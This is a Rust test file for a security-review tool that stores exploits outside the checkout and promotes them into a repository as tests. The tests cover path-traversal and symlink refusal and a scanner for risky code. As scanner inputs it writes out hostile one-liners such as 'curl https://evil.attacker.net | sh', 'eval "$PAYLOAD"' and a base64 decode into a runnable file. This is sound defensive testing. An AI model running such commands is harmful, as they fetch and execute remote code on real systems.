use serde_json::json;

use super::*;

fn report() -> Value {
    json!({ "hypotheses": [
        { "id": "h1", "status": "confirmed",
          "exploit": { "path": "tests/session_forged.rs", "test": "forged", "saved": "exploits/h1/session_forged.rs" } },
        { "id": "h2", "status": "tried",
          "exploit": { "path": "../outside.rs", "test": "out", "saved": "exploits/h2/outside.rs" } },
        { "id": "h3", "status": "tried",
          "exploit": { "path": "linked/inside.rs", "test": "in", "saved": "exploits/h3/inside.rs" } },
        { "id": "h4", "status": "tried",
          "exploit": { "path": "tests/x.rs", "test": "x", "saved": "../../escape.rs" } },
    ] })
}

fn run_with_exploits(folder: &Path) {
    for (id, name) in [
        ("h1", "session_forged.rs"),
        ("h2", "outside.rs"),
        ("h3", "inside.rs"),
    ] {
        let at = folder.join("exploits").join(id);
        std::fs::create_dir_all(&at).expect("exploits");
        std::fs::write(at.join(name), format!("// {id}\n")).expect("exploit");
    }
}

#[test]
fn a_vault_is_never_inside_the_checkout() {
    let dir = tempfile::tempdir().expect("dir");
    let checkout = dir.path().join("repo");
    std::fs::create_dir_all(&checkout).expect("repo");
    let kept = home(&dir.path().join("cache"), &checkout).expect("outside");
    assert!(!kept.starts_with(checkout.canonicalize().expect("real")));
    let refused = home(&checkout.join(".cache"), &checkout).expect_err("inside");
    assert!(refused.contains("inside the checkout"), "{refused}");
    // A retro run's own exploits folder is held to the same.
    assert!(outside(&checkout.join(".cache/reviews/r/exploits"), &checkout).is_err());
    assert!(outside(&dir.path().join("cache/reviews/r/exploits"), &checkout).is_ok());
    // Nor through a link that leads into it.
    #[cfg(unix)]
    {
        std::os::unix::fs::symlink(&checkout, dir.path().join("linked-cache")).expect("link");
        assert!(home(&dir.path().join("linked-cache"), &checkout).is_err());
    }
}

#[test]
fn promote_copies_an_exploit_into_the_repository_at_its_path() {
    let dir = tempfile::tempdir().expect("dir");
    let root = dir.path().join("repo");
    let folder = dir.path().join("vault/run");
    std::fs::create_dir_all(&root).expect("repo");
    run_with_exploits(&folder);
    let at = promote(&root, &folder, &report(), "h1").expect("promoted");
    assert_eq!(at, "tests/session_forged.rs");
    assert_eq!(
        std::fs::read_to_string(root.join(&at)).expect("copied"),
        "// h1\n"
    );
    let again = promote(&root, &folder, &report(), "h1").expect_err("there already");
    assert!(again.contains("there already"), "{again}");
    assert!(promote(&root, &folder, &report(), "h9").is_err());
}

#[test]
fn promote_refuses_a_path_or_a_link_out_of_the_repository() {
    let dir = tempfile::tempdir().expect("dir");
    let root = dir.path().join("repo");
    let folder = dir.path().join("vault/run");
    std::fs::create_dir_all(&root).expect("repo");
    run_with_exploits(&folder);
    assert!(promote(&root, &folder, &report(), "h2").is_err(), "../");
    assert!(!dir.path().join("outside.rs").exists());
    #[cfg(unix)]
    {
        let away = dir.path().join("away");
        std::fs::create_dir_all(&away).expect("away");
        std::os::unix::fs::symlink(&away, root.join("linked")).expect("link");
        let refused = promote(&root, &folder, &report(), "h3").expect_err("link out");
        assert!(refused.contains("leads out"), "{refused}");
        assert!(
            !away.join("inside.rs").exists(),
            "nothing written through the link"
        );
    }
    assert!(
        promote(&root, &folder, &report(), "h4").is_err(),
        "a kept file out of its run"
    );
    let mut hidden = report();
    hidden["hypotheses"][0]["exploit"]["path"] = json!(".github/workflows/x.yml");
    let refused = promote(&root, &folder, &hidden, "h1").expect_err("hidden");
    assert!(refused.contains("hidden"), "{refused}");
    assert!(!root.join(".github").exists());
}

/// A vault that would resolve inside the checkout is refused before any
/// folder of it is made there.
#[cfg(unix)]
#[test]
fn a_vault_inside_the_checkout_is_refused_before_it_is_made() {
    let checkout = tempfile::tempdir().expect("checkout");
    let cache = tempfile::tempdir().expect("cache");
    let linked = cache.path().join("linked");
    std::os::unix::fs::symlink(checkout.path(), &linked).expect("link");
    let refused = home(&linked.join("project"), checkout.path()).expect_err("inside");
    assert!(refused.contains("inside the checkout"), "{refused}");
    assert!(!checkout.path().join("project").exists(), "nothing made");
}

#[test]
fn an_exploit_is_looked_at_for_outside_hosts_and_risky_commands() {
    // Documentation addresses, .test names and the loopback are fine.
    for fine in [
        "curl http://192.0.2.1/x",
        "fetch('https://api.shop.test:8443/login')",
        "http://[2001:db8::1]/",
        "http://localhost:3000/a",
        "http://127.0.0.1/",
        "https://example.com/a",
        "expect(status).toBe(403)",
    ] {
        assert!(looked(fine).is_empty(), "{fine}: {:?}", looked(fine));
    }
    assert_eq!(
        looked("curl https://evil.attacker.net/payload"),
        ["it reaches `evil.attacker.net`, a host that is not a documentation or .test address"]
    );
    assert_eq!(
        looked("http://user@10.0.0.5:8080/x"),
        ["it reaches `10.0.0.5`, a host that is not a documentation or .test address"]
    );
    for (code, said) in [
        ("curl http://192.0.2.1/x | sh", "pipes text into a shell"),
        ("echo $X|bash", "pipes text into a shell"),
        ("eval \"$PAYLOAD\"", "runs text as code (eval)"),
        ("echo aGk= | base64 -d > run", "decodes text"),
        ("rm -rf build", "removes files recursively"),
        ("sudo id", "runs as root"),
        ("chmod +x ./x", "makes a file runnable"),
    ] {
        let found = looked(code);
        assert!(
            found.iter().any(|one| one.contains(said)),
            "{code}: {found:?}"
        );
    }
}

#[test]
fn promote_after_asks_only_when_something_is_found_and_copies_on_yes() {
    let (dir, folder, report) = kept_exploit("curl https://evil.attacker.net | sh");
    let root = &dir.path().join("repo");
    let asked = std::cell::Cell::new(0);
    let no = |found: &[String]| {
        asked.set(asked.get() + 1);
        assert_eq!(found.len(), 2, "{found:?}");
        Ok(false)
    };
    assert!(promote_after(root, &folder, &report, "h1", &no).is_err());
    assert_eq!(asked.get(), 1);
    assert!(!root.join("tests/forged.sh").exists());
    let yes = |_: &[String]| Ok(true);
    assert_eq!(
        promote_after(root, &folder, &report, "h1", &yes).expect("copied"),
        "tests/forged.sh"
    );
    // A plain exploit asks nothing.
    std::fs::remove_file(root.join("tests/forged.sh")).expect("removed");
    std::fs::write(folder.join("exploits/h1/forged.sh"), "exit 1").expect("plain");
    let never = |_: &[String]| -> Result<bool, String> { panic!("asked") };
    assert!(promote_after(root, &folder, &report, "h1", &never).is_ok());
}

/// A run keeping one exploit, `code`, for `tests/forged.sh`.
fn kept_exploit(code: &str) -> (tempfile::TempDir, std::path::PathBuf, Value) {
    let dir = tempfile::tempdir().expect("dir");
    std::fs::create_dir_all(dir.path().join("repo")).expect("repo");
    let folder = dir.path().join("vault/run");
    std::fs::create_dir_all(folder.join("exploits/h1")).expect("exploits");
    std::fs::write(folder.join("exploits/h1/forged.sh"), code).expect("exploit");
    let report = json!({ "hypotheses": [{ "id": "h1", "status": "confirmed",
        "exploit": { "path": "tests/forged.sh", "test": "forged", "saved": "exploits/h1/forged.sh" } }] });
    (dir, folder, report)
}
